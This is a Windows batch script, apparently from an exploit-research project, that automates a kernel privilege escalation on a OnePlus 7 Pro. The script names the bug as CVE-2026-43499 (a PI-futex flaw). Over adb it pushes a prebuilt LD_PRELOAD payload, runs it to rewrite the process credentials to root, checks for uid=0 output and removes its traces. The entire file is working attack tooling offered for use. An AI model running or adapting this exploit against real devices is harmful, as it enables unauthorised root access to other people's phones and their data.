@echo off
rem Temporary root on OnePlus 7 Pro (GM1910, 4.14.190-perf+ / SM8150)
rem via CVE-2026-43499 (PI-futex proxy-lock rollback) + sigreturn vregs
rem overlay + parked select() fops table, then a cred rewrite.
rem
rem   run-root.bat                 single attached device
rem   run-root.bat -s <serial>     choose a device
rem   run-root.bat -k              keep the pushed payload on the device
rem   run-root.bat -h              help
rem
rem The exploit only rewrites this process's cred; SELinux stays enforcing.
rem A reboot clears the temporary root.
setlocal EnableExtensions
set "ROOT=%~dp0"
set "DEV_TMP=/data/local/tmp"
set "PAYLOAD_NAME=lspriv-root.so"
set "BIN=%ROOT%research\cve-2026-43499\attempt\exploit\preload.so"
set "SERIAL="
set "KEEP=0"

:parse
if "%~1"=="" goto ready
if /i "%~1"=="-s" goto arg_serial
if /i "%~1"=="--serial" goto arg_serial
if /i "%~1"=="-k" (set "KEEP=1" & shift & goto parse)
if /i "%~1"=="--keep" (set "KEEP=1" & shift & goto parse)
if /i "%~1"=="-h" goto usage
if /i "%~1"=="--help" goto usage
echo unknown option: %~1
exit /b 2

:arg_serial
if "%~2"=="" (
    echo -s needs a value
    exit /b 2
)
set "SERIAL=%~2"
shift
shift
goto parse

:ready
where adb >nul 2>&1
if errorlevel 1 (
    echo FAILED: adb not found in PATH
    exit /b 1
)
if not exist "%BIN%" (
    echo FAILED: payload missing: %BIN%
    echo build it first:
    echo   make -C research\cve-2026-43499\attempt\exploit NDK=%%NDK%%
    exit /b 1
)

if not "%SERIAL%"=="" goto have_serial
set "COUNT=0"
for /f "skip=1 tokens=2" %%d in ('adb devices') do if "%%d"=="device" set /a COUNT+=1
if not "%COUNT%"=="1" (
    echo FAILED: expected exactly one device, found %COUNT% ^(use -s ^<serial^>^)
    exit /b 1
)
set "ADB=adb"
goto after_serial

:have_serial
set "ADB=adb -s %SERIAL%"

:after_serial

call :shell_line BOOT "getprop sys.boot_completed"
if not "%BOOT%"=="1" (
    echo FAILED: device not booted ^(sys.boot_completed=%BOOT%^)
    exit /b 1
)

echo ==^> device
%ADB% shell id
echo ==^> push payload
%ADB% push "%BIN%" "%DEV_TMP%/%PAYLOAD_NAME%" >nul
if errorlevel 1 (
    echo FAILED: push failed
    exit /b 1
)

echo ==^> run exploit ^(about a minute; temporary root^)
%ADB% shell "cd %DEV_TMP% && LD_PRELOAD=./%PAYLOAD_NAME% id" > "%TEMP%\lspriv_out.txt" 2>&1
type "%TEMP%\lspriv_out.txt"

rem success markers observed in this build's live output:
rem   "uid=0 euid=0"     cred rewrite line (fops.c)
rem   "uid=0(root)"      the runner's own id output after the constructor
findstr /c:"uid=0 euid=0" "%TEMP%\lspriv_out.txt" >nul
if errorlevel 1 (
    echo FAILED: cred rewrite not confirmed
    goto cleanup_fail
)
findstr /c:"uid=0(root)" "%TEMP%\lspriv_out.txt" >nul
if errorlevel 1 (
    echo FAILED: id output is not root
    goto cleanup_fail
)

echo ==^> verify
set "ENF="
call :shell_line ENF "getenforce"
if "%ENF%"=="" (
    timeout /t 1 /nobreak >nul
    call :shell_line ENF "getenforce"
)
if "%ENF%"=="" set "ENF=unknown"
echo   selinux: %ENF%

echo ==^> cleanup
if "%KEEP%"=="0" %ADB% shell "rm -f %DEV_TMP%/%PAYLOAD_NAME% %DEV_TMP%/log_*.txt" >nul 2>&1
del "%TEMP%\lspriv_out.txt" >nul 2>&1
echo OK: temporary root; reboot to clear
exit /b 0

:cleanup_fail
if "%KEEP%"=="0" %ADB% shell "rm -f %DEV_TMP%/%PAYLOAD_NAME% %DEV_TMP%/log_*.txt" >nul 2>&1
del "%TEMP%\lspriv_out.txt" >nul 2>&1
exit /b 1

:shell_line
rem %1 = variable name, %2 = command; reads the first output line into %1
set "%~1="
%ADB% shell %~2 > "%TEMP%\lspriv_line.txt" 2>nul
if exist "%TEMP%\lspriv_line.txt" set /p "%~1="<"%TEMP%\lspriv_line.txt"
del "%TEMP%\lspriv_line.txt" >nul 2>&1
exit /b 0

:usage
echo Usage: run-root.bat [options]
echo.
echo   -s, --serial ^<SN^>   adb serial (needed when several devices are attached)
echo   -k, --keep          keep the pushed payload on the device
echo   -h, --help          this help
echo.
echo Flow: check device -^> push payload -^> run exploit -^> verify uid=0 and
echo       Enforcing -^> remove payload and logs. Reboot clears the root.
exit /b 0
